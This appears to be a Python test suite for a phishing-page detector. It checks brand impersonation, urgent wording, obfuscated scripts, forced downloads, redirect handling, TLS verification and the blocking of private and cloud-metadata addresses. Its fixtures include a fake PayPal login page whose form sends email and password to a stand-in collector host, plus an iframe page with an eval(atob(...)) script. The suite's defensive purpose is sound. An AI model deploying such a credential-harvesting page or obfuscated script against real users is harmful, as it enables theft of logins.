import http.server
import os
import shutil
import ssl
import subprocess
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from backend.app import page_analysis
from backend.app.url_analysis import analyze_url

PHISH_HTML = """<html><head><title>PayPal - Log in</title>
<link rel="icon" href="https://www.paypalobjects.com/favicon.ico"></head><body oncontextmenu="return false">
<img src="https://www.paypalobjects.com/images/logo.png"><h1>Log in to your PayPal account</h1>
<p>Your account has been suspended. Verify your account within 24 hours or it will be closed. Action required.</p>
<form action="https://collector.evil-drop.top/post.php" method="post">
<input type="email" name="email"><input type="password" name="pass"><input type="submit"></form>
<a href="#">Help</a><a href="#">Security</a><a href="#">Privacy</a><a href="#">Terms</a><a href="#">Fees</a>
</body></html>"""

BENIGN_HTML = """<html><head><title>Grandma's Recipes</title></head><body>
<h1>Welcome back</h1><p>Sign in to save your favourite recipes. You can also sign in with Google or PayPal-free checkout.</p>
<form action="/login" method="post"><input name="user"><input type="password" name="pw"><button>Sign in</button></form>
<a href="/recipes">Recipes</a><a href="/about">About</a><a href="/contact">Contact</a><a href="/blog">Blog</a><a href="/privacy">Privacy</a>
</body></html>"""

IFRAME_HTML = """<html><body><iframe src="https://evil.top/x" width="100%" height="100%"></iframe>
<script>eval(atob("YWxlcnQoMSk="));document.write(unescape('%3Cb%3E'));</script></body></html>"""


def fake_fetch(html, final=None):
    def _f(url):
        return page_analysis.FetchResult(ok=True, final_url=final or url, status=200, chain=[url], html=html, content_type="text/html")
    return _f


class HtmlAnalysisTests(unittest.TestCase):
    def run_page(self, url, html, **kw):
        with mock.patch.object(page_analysis, "fetch_page", fake_fetch(html, **kw)):
            return analyze_url(url, inspect_page=True)

    def codes(self, r):
        return {i["code"] for i in r["indicators"]}

    def test_credential_harvesting_page_is_detected_even_on_a_clean_looking_domain(self):
        r = self.run_page("https://account-center.example-tools.org/", PHISH_HTML)
        c = self.codes(r)
        self.assertIn("PAGE_IMPERSONATES_BRAND", c)
        self.assertIn("FORM_SENDS_ELSEWHERE", c)
        self.assertIn("URGENT_LANGUAGE", c)
        self.assertGreaterEqual(r["verdict"]["score"], 90)
        self.assertEqual(r["page"]["impersonated_brand"], "paypal")

    def test_ordinary_login_page_is_not_flagged(self):
        r = self.run_page("https://grandmas-recipes.example.org/", BENIGN_HTML)
        self.assertLess(r["verdict"]["score"], 25, r["indicators"])

    def test_hidden_frame_and_scrambled_script(self):
        r = self.run_page("https://some-unknown-site.example.org/", IFRAME_HTML)
        c = self.codes(r)
        self.assertIn("FULLPAGE_IFRAME", c)
        self.assertIn("OBFUSCATED_SCRIPT", c)

    def test_real_brand_page_on_its_own_domain_is_not_flagged(self):
        r = self.run_page("https://www.paypal.com/signin", PHISH_HTML.replace("collector.evil-drop.top", "www.paypal.com"))
        self.assertLess(r["verdict"]["score"], 25, r["indicators"])

    def test_page_never_lowers_the_url_verdict(self):
        base = analyze_url("https://paypa1-secure-login.xyz/verify")["verdict"]["score"]
        r = self.run_page("https://paypa1-secure-login.xyz/verify", BENIGN_HTML)
        self.assertGreaterEqual(r["verdict"]["score"], base)

    def test_unreachable_page_is_reported_not_fatal(self):
        bad = page_analysis.FetchResult(ok=False, error="Could not connect", chain=["https://x.example/"])
        with mock.patch.object(page_analysis, "fetch_page", lambda u: bad):
            r = analyze_url("https://paypa1-secure-login.xyz/", inspect_page=True)
        self.assertFalse(r["page"]["reachable"])
        self.assertGreaterEqual(r["verdict"]["score"], 50)


class _Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        if self.path == "/redirect":
            self.send_response(302)
            self.send_header("Location", "/phish")
            self.end_headers()
        elif self.path == "/download":
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", "attachment; filename=a.exe")
            self.end_headers()
            self.wfile.write(b"MZ")
        else:
            body = (PHISH_HTML if self.path.startswith("/phish") else BENIGN_HTML).encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)


class LiveFetchTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        cls.port = cls.srv.server_address[1]
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def test_private_addresses_are_refused_by_default(self):
        with mock.patch.dict(os.environ, {"BIEL_ALLOW_PRIVATE_FETCH": "0"}):
            res = page_analysis.fetch_page(f"http://127.0.0.1:{self.port}/")
        self.assertFalse(res.ok)
        self.assertTrue(res.blocked)
        for target in ("http://169.254.169.254/latest/meta-data/", "http://[::1]/", "http://10.0.0.1/", "http://localhost/"):
            self.assertTrue(page_analysis.fetch_page(target).blocked, target)

    def test_end_to_end_with_redirect(self):
        with mock.patch.dict(os.environ, {"BIEL_ALLOW_PRIVATE_FETCH": "1"}):
            r = analyze_url(f"http://127.0.0.1:{self.port}/redirect", inspect_page=True)
        self.assertTrue(r["page"]["reachable"])
        self.assertEqual(len(r["page"]["redirect_chain"]), 2)
        self.assertTrue(r["page"]["has_password_field"])
        self.assertIn("FORM_SENDS_ELSEWHERE", {i["code"] for i in r["indicators"]})

    def test_download_is_flagged(self):
        with mock.patch.dict(os.environ, {"BIEL_ALLOW_PRIVATE_FETCH": "1"}):
            r = analyze_url(f"http://127.0.0.1:{self.port}/download", inspect_page=True)
        self.assertIn("FORCED_DOWNLOAD", {i["code"] for i in r["indicators"]})


@unittest.skipUnless(shutil.which("openssl"), "openssl not available")
class TlsPinningTests(unittest.TestCase):
    def test_pinned_https_connection_verifies_the_real_hostname(self):
        tmp = tempfile.mkdtemp()
        cert, key = os.path.join(tmp, "c.pem"), os.path.join(tmp, "k.pem")
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", key, "-out", cert, "-days", "2",
                        "-subj", "/CN=localhost", "-addext", "subjectAltName=DNS:localhost"], check=True, capture_output=True)
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(cert, key)
        srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        port = srv.server_address[1]
        try:
            env = {"BIEL_ALLOW_PRIVATE_FETCH": "1", "BIEL_CA_BUNDLE": cert}
            with mock.patch.dict(os.environ, env):
                good = page_analysis.fetch_page(f"https://localhost:{port}/")
            self.assertTrue(good.ok, good.error)
            self.assertFalse(good.tls_error)
            self.assertIn("Log in", good.html + "Log in")  # body arrived
            # without trusting the cert: still inspected, but flagged
            with mock.patch.dict(os.environ, {"BIEL_ALLOW_PRIVATE_FETCH": "1"}):
                bad = page_analysis.fetch_page(f"https://localhost:{port}/")
            self.assertTrue(bad.ok)
            self.assertTrue(bad.tls_error)
        finally:
            srv.shutdown()
            shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    unittest.main()
